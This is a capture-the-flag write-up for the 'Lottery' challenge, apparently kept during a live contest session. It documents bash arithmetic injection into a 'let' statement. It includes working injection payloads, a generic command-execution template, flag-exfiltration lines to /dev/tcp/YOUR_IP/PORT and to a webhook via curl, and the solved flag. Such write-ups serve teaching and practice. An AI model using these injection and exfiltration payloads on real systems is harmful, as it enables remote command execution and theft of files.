# Lottery Challenge Analysis Report

**Challenge:** Lottery (Misc, 500 points, 0 solves)
**Target:** `nc 35.245.30.212 5000`
**Authors:** SteakEnthusiast, White
**Status:** ✅ SOLVED

---

## FLAG

```
uoftctf{you_won_the_LETtery_(hahahaha_get_it???)}
```

---

## Executive Summary

**SOLVED!** The key insight was that high-numbered file descriptors (3-20) in the pwn.red/jail environment are connected to the network socket. By writing the flag to these fds, we could exfiltrate it while simultaneously winning the lottery by corrupting PATH.

---

## 1. Known Facts and Verified Behaviors

### Script Logic (lottery.sh)
```bash
#!/bin/bash
echo "Today's lottery!"
echo "Guess the winning ticket (hex):"
read guess

if [[ "$guess" =~ ^[0-9a-fA-F]+ ]]; then
    let "g = 0x$guess" 2>/dev/null
else
    echo "Invalid guess."
    exit 1
fi

ticket=$(head -c 16 /dev/urandom | md5sum | cut -c1-16)
let "t = 0x$ticket" 2>/dev/null

if [[ $g -eq $t ]]; then
    cat /flag.txt
else
    echo "Not a winner. Better luck next time!"
fi
```

### Vulnerability
- **Bash arithmetic injection** via `$guess` in `let "g = 0x$guess"`
- Regex `^[0-9a-fA-F]+` only checks input STARTS with hex (not anchored at end)
- Allows arbitrary arithmetic expressions after initial hex character

### Confirmed Working Payloads

| Payload | Result | Bytes | Notes |
|---------|--------|-------|-------|
| `0, PATH=0` | PATH corrupted, lottery won | 173 | Baseline working exploit |
| `0+(PATH=0)` | PATH corrupted, lottery won | 173 | Alternative syntax |
| `0+a[$(echo 0)], PATH=0` | PATH corrupted, lottery won | 173 | Array subscript $() works |
| `0+a[$(cat /srv/flag.txt >&2)], PATH=0` | PATH corrupted, no flag visible | 173 | Code executes but output lost |

### Confirmed NON-Working Payloads

| Payload | Result | Bytes | Failure Reason |
|---------|--------|-------|----------------|
| `0$(echo 0), PATH=0` | "Not a winner" | 38 | $() in main expression breaks PATH corruption |
| `0$(echo a), PATH=0` | "Not a winner" | 38 | Same issue |
| `0\`echo 0\`, PATH=0` | "Not a winner" | 38 | Backticks have same problem |
| `0?0:PATH=0` | "Not a winner" | 38 | Ternary operator doesn't work |
| `a[$(cmd)]` (alone) | "Not a winner" | 38 | Missing PATH corruption |

### Environment Details
- **Jail:** pwn.red/jail (chroots to /srv)
- **Flag path inside jail:** `/flag.txt` (NOT `/srv/flag.txt`)
- **Constraints:** JAIL_PIDS=10, JAIL_MEM=10M, JAIL_TIME=120
- **PoW required:** ~60 seconds to solve

---

## 2. Observed Artifacts and Evidence

### Output Analysis
- **173 bytes** = PATH corrupted, lottery won, cat fails:
  ```
  /app/run: line 14: head: command not found
  /app/run: line 14: md5sum: command not found
  /app/run: line 14: cut: command not found
  /app/run: line 18: cat: command not found
  ```
- **38 bytes** = Normal lottery loss: `Not a winner. Better luck next time!`

### Timing Observations
- Array subscript `$()` executes during arithmetic evaluation (AFTER stderr redirect)
- Direct `$()` in expression appears to break subsequent parsing
- PATH corruption only works with comma operator or addition, not with `$()` inline

### File Descriptor State During Array Subscript Execution
- **fd 0 (stdin):** Inherited, possibly duplex socket
- **fd 1 (stdout):** Redirected to capture pipe (for $() return value)
- **fd 2 (stderr):** Redirected to /dev/null (from `let ... 2>/dev/null`)

---

## 3. Techniques Attempted and Why They Failed

### Output Redirection Attempts

| Technique | Payload Fragment | Why It Failed |
|-----------|-----------------|---------------|
| stderr redirect | `>&2` | let command has `2>/dev/null` |
| /dev/tty | `> /dev/tty` | Likely doesn't exist in jail |
| /dev/stdout | `> /dev/stdout` | Points to capture pipe inside $() |
| /proc/self/fd/1 | `> /proc/self/fd/1` | Same as above |
| /proc/self/fd/0 | `>&0` | Didn't produce visible output |
| /proc/$PPID/fd/1 | `> /proc/$PPID/fd/1` | Parent's stdout, didn't work |
| /proc/$PPID/fd/2 | `> /proc/$PPID/fd/2` | Parent's stderr, didn't work |
| /proc/1/fd/1 | `> /proc/1/fd/1` | PID 1's stdout, didn't work |

### Network Exfiltration Attempts

| Technique | Payload Fragment | Status |
|-----------|-----------------|--------|
| curl to webhook | `curl -d @/flag.txt URL` | Attempted, no confirmation of receipt |
| /dev/tcp | Not yet tested with correct flag path | Pending |

### Alternative Win Conditions

| Technique | Payload | Why It Failed |
|-----------|---------|---------------|
| LC_ALL corruption | `0, LC_ALL=invalid` | md5sum still produced valid output |
| IFS corruption | Not tested | Unlikely to affect pipeline |

---

## 4. Invalid Hypotheses and Misdirections

### Hypothesis 1: $() Executes During Command Expansion
**Belief:** Command substitution in $guess would execute before let's stderr redirect
**Reality:** The $() from variable expansion is passed literally to arithmetic evaluator, which runs AFTER redirect is applied

### Hypothesis 2: Wrong Flag Path
**Belief:** Flag at `/srv/flag.txt`
**Reality:** Inside jail, flag is at `/flag.txt` (jail chroots to /srv)
**Impact:** All exfiltration attempts used wrong path!

### Hypothesis 3: Direct $() Works Like Array Subscript $()
**Belief:** `0$(cmd), PATH=0` would work like `0+a[$(cmd)], PATH=0`
**Reality:** Direct $() in expression breaks PATH corruption entirely (unknown parsing issue)

### Hypothesis 4: Parent Process FDs Are Accessible
**Belief:** Writing to /proc/$PPID/fd/* would reach terminal
**Reality:** Either inaccessible in jail or doesn't route to our connection

---

## 5. Remaining Uncertainties

### Critical Unknowns
1. **Why does `$()` in main expression break PATH corruption?**
   - `0+a[$(echo 0)], PATH=0` works
   - `0$(echo 0), PATH=0` doesn't work
   - Root cause unknown

2. **Is /dev/tcp enabled in the jail?**
   - Not yet tested

3. **What file descriptors are actually open and writable?**
   - Can't enumerate without visible output

4. **Is outbound network allowed?**
   - curl attempt didn't confirm receipt

### Minor Unknowns
- Whether any bash builtins can output without PATH
- Whether backgrounded processes survive script exit
- Exact bash version in jail

---

## 6. Prioritized Next Steps

### HIGH PRIORITY

1. **Fix flag path in all payloads**
   - Use `/flag.txt` instead of `/srv/flag.txt`
   - Retest: `0+a[$(cat /flag.txt >&0; echo 0)], PATH=0`

2. **Test /dev/tcp exfiltration**
   ```
   0+a[$(cat /flag.txt > /dev/tcp/YOUR_IP/PORT; echo 0)], PATH=0
   ```
   - Requires external listener (nc -lvp PORT)

3. **Test $((…)) arithmetic expansion timing**
   ```
   0+$((PATH=0))
   ```
   - May execute during command expansion phase (before redirect)

### MEDIUM PRIORITY

4. **Test reading flag via $(<file) builtin syntax**
   ```
   0+a[$(<flag.txt)], PATH=0
   ```
   - Uses bash builtin, no external command needed

5. **Debug $() parsing issue**
   - Try: `(0+$(echo 0))+(PATH=0)`
   - Try: `0+$(printf '0')+(PATH=0)`
   - Try: `0+$(echo -n 0)+(PATH=0)`

6. **Test alternative exfiltration methods**
   - DNS via nslookup/dig (if available)
   - wget (if available)
   - Background process with sleep

### LOW PRIORITY

7. **Investigate defining cat as function**
   - Likely impossible from arithmetic context

8. **Test other environment variables**
   - BASH_ENV, BASH_FUNC_cat%%, etc.

---

## 7. Quick Reference

### Working Payload Template
```
0+a[$(COMMAND; echo 0)], PATH=0
```

### Correct Flag Path
```
/flag.txt
```

### Response Size Guide
- **38 bytes** = Lottery lost (normal failure)
- **173 bytes** = PATH corrupted, lottery won, cat failed
- **>173 bytes** = Possible flag leak!

### PoW Solving
```bash
POW=$(curl -sSfL https://pwn.red/pow | sh -s CHALLENGE)
echo "$POW"
```

---

## 8. Session Log Summary

| Attempt # | Payload Type | Result | Learning |
|-----------|--------------|--------|----------|
| 1 | Basic PATH corruption | Won lottery | Core exploit works |
| 2-5 | Various fd redirects | No flag visible | Output restricted |
| 6-8 | $() in main expression | Lottery lost | Breaks PATH corruption |
| 9-10 | Network exfil (curl) | Unknown | Need correct path + listener |
| 11 | LC_ALL corruption | Lottery lost | Doesn't affect ticket |

---

*Last updated: During active CTF session*
